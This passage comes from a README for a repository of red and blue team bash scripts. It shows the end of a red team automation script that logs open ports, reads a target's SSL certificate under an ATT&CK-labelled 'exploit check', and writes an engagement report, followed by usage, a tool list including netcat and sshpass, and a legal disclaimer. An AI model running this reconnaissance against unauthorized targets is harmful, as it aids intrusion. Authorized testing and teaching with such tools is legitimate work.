        echo "  [OPEN] $TARGET_IP:$PORT" | tee -a "$OUTPUT_DIR/scan/open_ports.txt"
done

# PHASE 3: EXPLOIT CHECKS
header "PHASE 3: VULNERABILITY CHECKS"
log_ttp "T1190 — Exploit Public-Facing Application"
BANNER=$(echo | timeout 3 openssl s_client -connect "$TARGET_IP:443" 2>/dev/null | \
         openssl x509 -noout -dates 2>/dev/null)
echo "$BANNER" > "$OUTPUT_DIR/exploit_check/ssl_cert.txt"
echo "  [+] SSL certificate info collected"

# PHASE 4: REPORT GENERATION
header "PHASE 4: REPORT GENERATION"
REPORT="$OUTPUT_DIR/report/engagement_report.txt"
{
    echo "RED TEAM ENGAGEMENT REPORT"
    echo "Engagement: $ENGAGEMENT"
    echo "Target: $TARGET ($TARGET_IP)"
    echo "Date: $(date -u)"
    echo "Operator: $(whoami)@$(hostname)"
    echo ""
    echo "TTPs Executed:"
    printf '  %s\n' "${TTPS[@]}"
    echo ""
    echo "Open Ports:"
    cat "$OUTPUT_DIR/scan/open_ports.txt" 2>/dev/null
} > "$REPORT"

echo "  [+] Report generated: $REPORT"
echo ""
echo "[✓] Engagement complete. All evidence: $OUTPUT_DIR/"
echo "[✓] $(wc -l < "$REPORT") lines in engagement report"
echo "[✓] ${#TTPS[@]} ATT&CK TTPs mapped"
```

**Usage:**
```bash
chmod +x redteam_auto.sh
./redteam_auto.sh 192.168.1.100 "Internal_Q4_2024"
./redteam_auto.sh example.com "External_Assessment"
```

**Use Case:** Full red team engagements, automated reporting, ATT&CK emulation planning

---

## Prerequisites

```bash
# Debian/Ubuntu
sudo apt-get install -y nmap netcat-traditional curl wget dnsutils whois \
                        smbclient rpcclient sshpass openssl iptables \
                        libssl-dev net-tools iproute2 tcpdump

# Verify key tools
which nc curl dig whois openssl sshpass smbclient
```

| Tool | Purpose |
|------|---------|
| `nmap` / `ss` / `netstat` | Port scanning and network enumeration |
| `nc` (netcat) | TCP connections, listeners, banners |
| `curl` / `wget` | HTTP interactions, web testing |
| `smbclient` / `rpcclient` | SMB/Windows enumeration |
| `sshpass` | Non-interactive SSH password authentication |
| `openssl` | SSL/TLS inspection and certificate analysis |
| `dig` / `host` | DNS queries and enumeration |
| `iptables` | Firewall rule management |
| `whois` | Domain/IP ownership lookups |
| `volatility3` | Memory forensics (Blue Team advanced) |

---

## Disclaimer

> **⚠️ LEGAL WARNING**
>
> All scripts in this repository are intended **solely for authorized security testing, educational purposes, CTF competitions, and professional red/blue team exercises**.
>
> - Always obtain **explicit written authorization** before testing any system.
> - Run Red Team scripts **only in isolated lab environments** or within the scope of a signed Rules of Engagement (ROE).
> - Unauthorized access to computer systems is a **criminal offense** under the Computer Fraud and Abuse Act (CFAA), UK Computer Misuse Act, and equivalent laws worldwide.
> - The authors accept **no liability** for misuse of these scripts.

---

## 🚀 GitHub Discoverability — Quick Checklist

> Add these **Topics** under your repo **Settings → About** to appear in GitHub search:

```
cybersecurity · bash · shell-script · blue-team · red-team · penetration-testing · soc
dfir · threat-hunting · ethical-hacking · linux-security · network-security
infosec · ctf · hardening · cis-benchmark · devsecops
```

---

## 🤝 Contributing

```bash
1. Fork this repository
2. git checkout -b feature/your-script-name
3. Add your script under bash/blue_team/ or bash/red_team/ (correct level folder)
4. Document it following the format in this README
5. Open a Pull Request with purpose, features, and usage
```

---

<div align="center">

**🔵 Defend. 🔴 Attack. 🟣 Secure Everything.**

*Built for cybersecurity professionals who live in the terminal.*

---

⭐ **Star** if it helped &nbsp;|&nbsp; 🍴 **Fork** to extend it &nbsp;|&nbsp; 🐛 **Issues** for bugs &nbsp;|&nbsp; 🤝 **PRs** welcome

➡️ [Master Setup Guide](./README_MASTER_SETUP.md) &nbsp;|&nbsp; ➡️ [Python Scripts](./README_Python_CyberSecurity.md)

</div>
